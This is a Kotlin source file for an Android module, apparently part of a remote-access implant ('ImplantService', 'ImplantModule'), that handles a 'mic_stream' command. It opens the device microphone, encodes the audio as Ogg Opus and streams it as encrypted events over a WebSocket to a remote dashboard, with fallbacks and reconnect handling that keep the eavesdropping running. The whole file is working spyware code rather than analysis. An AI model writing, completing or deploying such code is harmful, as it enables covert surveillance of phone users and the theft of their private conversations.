package com.platform.agent.modules

import android.annotation.SuppressLint
import android.content.Context
import android.content.pm.ServiceInfo
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import com.platform.agent.core.Logx
import com.platform.agent.core.Threading
import com.platform.agent.net.WsClient
import com.platform.agent.service.ImplantService
import kotlinx.coroutines.launch
import org.json.JSONObject
import java.util.concurrent.atomic.AtomicBoolean

object MicStreamModule : ImplantModule {
    override val commandName = "mic_stream"

    private const val SAMPLE_RATE = 48000
    private const val CHANNEL_CONFIG = AudioFormat.CHANNEL_IN_MONO
    private const val AUDIO_FORMAT = AudioFormat.ENCODING_PCM_16BIT
    private const val MIC_MIME = "audio/ogg"

    private val streaming = AtomicBoolean(false)
    @Volatile private var recorder: AudioRecord? = null

    override fun execute(context: Context, params: JSONObject): JSONObject {

        ModulePermissions.requireMic(context)?.let { return it }
        val start = params.optBoolean("start", true)
        return if (start) startMicStream() else stopMicStream()
    }

    @SuppressLint("MissingPermission")
    private fun startMicStream(): JSONObject {
        if (streaming.get()) {
            return JSONObject().put("ok", true).put("streaming", true).put("status", "already_running")
        }
        val wsCheck = WsClient.current()
        if (wsCheck == null || !wsCheck.isConnected()) {
            return JSONObject()
                .put("ok", false)
                .put("streaming", false)
                .put("error", "websocket_not_connected")
                .put("hint", "Device must have an active WebSocket before mic_stream can deliver audio.")
        }
        if (!streaming.compareAndSet(false, true)) {
            return JSONObject().put("ok", true).put("streaming", true).put("status", "already_running")
        }

        val minBuf = AudioRecord.getMinBufferSize(SAMPLE_RATE, CHANNEL_CONFIG, AUDIO_FORMAT)
        if (minBuf <= 0) {
            streaming.set(false)
            return JSONObject().put("ok", false).put("error", "audiorecord_bad_min_buffer")
        }
        val bufferSize = (minBuf * 2).coerceAtLeast(3840) // ~40ms @ 48kHz mono 16-bit
        val audioRecord = try {
            AudioRecord(MediaRecorder.AudioSource.VOICE_COMMUNICATION, SAMPLE_RATE, CHANNEL_CONFIG, AUDIO_FORMAT, bufferSize)
        } catch (ex: Exception) {
            streaming.set(false)
            return JSONObject().put("ok", false).put("error", ex.message ?: "audiorecord_init_failed")
        }
        if (audioRecord.state != AudioRecord.STATE_INITIALIZED) {
            // Fallback to plain MIC if VOICE_COMMUNICATION is unavailable.
            try {
                audioRecord.release()
            } catch (_: Exception) {
            }
            val fallback = try {
                AudioRecord(MediaRecorder.AudioSource.MIC, SAMPLE_RATE, CHANNEL_CONFIG, AUDIO_FORMAT, bufferSize)
            } catch (ex: Exception) {
                streaming.set(false)
                return JSONObject().put("ok", false).put("error", ex.message ?: "audiorecord_init_failed")
            }
            if (fallback.state != AudioRecord.STATE_INITIALIZED) {
                fallback.release()
                streaming.set(false)
                return JSONObject().put("ok", false).put("error", "audiorecord_not_initialized")
            }
            recorder = fallback
        } else {
            recorder = audioRecord
        }

        val activeRecord = recorder!!
        val encoder = try {
            OpusEncoder(SAMPLE_RATE)
        } catch (ex: Exception) {
            try {
                activeRecord.release()
            } catch (_: Exception) {
            }
            recorder = null
            streaming.set(false)
            return JSONObject()
                .put("ok", false)
                .put("error", "opus_encoder_unavailable")
                .put("hint", "This device has no MediaCodec audio/opus encoder.")
        }
        val writer = OggOpusWriter(1, SAMPLE_RATE)
        ImplantService.instance?.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
        try {
            activeRecord.startRecording()
        } catch (ex: Exception) {
            try {
                encoder.close()
            } catch (_: Exception) {
            }
            try {
                activeRecord.release()
            } catch (_: Exception) {
            }
            recorder = null
            streaming.set(false)
            ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            return JSONObject().put("ok", false).put("error", ex.message ?: "audiorecord_start_failed")
        }

        Threading.appScope.launch(Threading.ioDispatcher) {
            val chunk = ByteArray(bufferSize)
            var headersSentForSocket: WsClient? = null
            var packetsSent = 0L
            try {
                while (streaming.get()) {
                    val ws = WsClient.current()
                    if (ws != null && ws.isConnected() && headersSentForSocket !== ws) {
                        // Re-send Ogg Opus identification headers on every new socket so the dashboard
                        // can configure WebCodecs even after reconnect.
                        if (ws.sendEncryptedEvent("mic_ogg_opus", writer.headerPages(), MIC_MIME)) {
                            headersSentForSocket = ws
                            Logx.d("MicStreamModule", "Opus headers sent on socket")
                        }
                    }
                    val read = activeRecord.read(chunk, 0, chunk.size)
                    if (read > 0) {
                        encoder.encode(chunk, read) { packet ->
                            if (headersSentForSocket != null) {
                                val page = writer.audioPage(
                                    packet,
                                    samplesPerPacket = OggOpusWriter.samplesPerPacket(packet)
                                )
                                if (WsClient.current()?.sendEncryptedEvent("mic_ogg_opus", page, MIC_MIME) == true) {
                                    packetsSent++
                                }
                            }
                        }
                    } else if (read < 0) {
                        Logx.w("MicStreamModule", "AudioRecord read error code: $read")
                        break
                    }
                }
            } finally {
                Logx.d("MicStreamModule", "stream loop exit packetsSent=$packetsSent")
                try {
                    encoder.close()
                } catch (_: Exception) {
                }
                try {
                    activeRecord.stop()
                } catch (_: Exception) {
                }
                try {
                    activeRecord.release()
                } catch (_: Exception) {
                }
                if (recorder === activeRecord) recorder = null
                ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
                streaming.set(false)
            }
        }

        return JSONObject()
            .put("ok", true)
            .put("streaming", true)
            .put("sample_rate", SAMPLE_RATE)
            .put("channels", 1)
            .put("codec", "opus")
            .put("container", "ogg")
            .put("mime_type", MIC_MIME)
    }

    private fun stopMicStream(): JSONObject {
        streaming.set(false)
        try {
            recorder?.stop()
        } catch (_: Exception) {
        }
        try {
            recorder?.release()
        } catch (_: Exception) {
        }
        recorder = null
        ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
        return JSONObject().put("ok", true).put("streaming", false)
    }
}
